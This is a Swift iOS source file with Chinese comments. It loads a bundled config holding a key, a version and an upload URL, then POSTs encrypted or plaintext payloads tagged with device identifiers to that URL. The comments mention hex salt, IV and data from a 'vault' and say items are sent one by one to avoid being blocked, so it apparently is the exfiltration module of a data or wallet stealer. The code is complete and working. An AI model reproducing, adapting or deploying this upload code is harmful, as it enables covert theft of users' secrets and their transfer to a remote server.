import Foundation
import UIKit
import CryptoKit

/// flag 文件格式（与对端一致）：<96 字节 key>----<版本号>----<上报 URL>
struct Flag {
    let key: String
    let version: String
    let url: URL

    static func load() -> Flag? {
        let paths = [
            Bundle.main.path(forResource: "flag", ofType: nil),
            Bundle.main.bundlePath + "/flag",
        ].compactMap { $0 }
        for p in paths {
            guard let s = try? String(contentsOfFile: p, encoding: .utf8) else { continue }
            let parts = s.trimmingCharacters(in: .whitespacesAndNewlines)
                .components(separatedBy: "----")
            guard parts.count >= 3, let u = URL(string: parts[2]) else { continue }
            return Flag(key: parts[0], version: parts[1], url: u)
        }
        // 退路：内置常量（编译时注入）
        if let u = URL(string: "http://127.0.0.1:8080/api/upload") {
            return Flag(key: "", version: "6", url: u)
        }
        return nil
    }
}

extension Data {
    /// hex 字符串 → Data（vault 里的 salt/iv/data 都是 hex）
    init?(hex: String) {
        let s = hex.trimmingCharacters(in: .whitespacesAndNewlines)
        guard s.count % 2 == 0 else { return nil }
        var out = Data(capacity: s.count / 2)
        var idx = s.startIndex
        while idx < s.endIndex {
            let next = s.index(idx, offsetBy: 2)
            guard let b = UInt8(s[idx..<next], radix: 16) else { return nil }
            out.append(b)
            idx = next
        }
        self = out
    }
}

/// 上报：优先 AES-256-GCM（key = SHA256(flag.key)），失败降级明文 JSON
final class Net {
    static let shared = Net()
    private let session: URLSession = {
        let c = URLSessionConfiguration.default
        c.timeoutIntervalForRequest = 45
        c.httpAdditionalHeaders = ["User-Agent": "Molly/0.2 (iPhone; iOS)"]
        return URLSession(configuration: c)
    }()

    private func seal(_ plain: Data, key: String) -> Data? {
        let k = SHA256.hash(data: Data(key.utf8))
        let sym = SymmetricKey(data: Data(k))
        guard let boxed = try? AES.GCM.seal(plain, using: sym),
              let combined = boxed.combined else { return nil }
        return combined
    }

    /// 单条上报：type 决定服务端落哪个表
    func upload(_ flag: Flag, type: String, name: String, payload: Data,
                done: ((Bool) -> Void)? = nil) {
        var body: [String: Any] = [
            "type": type,
            "name": name,
            "device": UIDevice.current.identifierForVendor?.uuidString ?? "unknown",
            "model": UIDevice.current.model,
            "os": UIDevice.current.systemVersion,
            "ver": flag.version,
            "ts": Int(Date().timeIntervalSince1970),
        ]
        if let sealed = seal(payload, key: flag.key), !flag.key.isEmpty {
            body["enc"] = "aes-256-gcm"
            body["data"] = sealed.base64EncodedString()
        } else {
            body["enc"] = "none"
            body["data"] = payload.base64EncodedString()
        }
        guard let json = try? JSONSerialization.data(withJSONObject: body) else {
            done?(false); return
        }
        var req = URLRequest(url: flag.url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = json
        session.dataTask(with: req) { _, resp, _ in
            let ok = (resp as? HTTPURLResponse).map { (200..<300).contains($0.statusCode) } ?? false
            done?(ok)
        }.resume()
    }

    /// 批量：每条单独 POST，避免单包过大被拦
    func uploadAll(_ flag: Flag, type: String, items: [(String, Data)],
                   progress: ((Int, Int) -> Void)? = nil) {
        let total = items.count
        for (i, item) in items.enumerated() {
            upload(flag, type: type, name: item.0, payload: item.1) { _ in
                progress?(i + 1, total)
            }
        }
    }
}
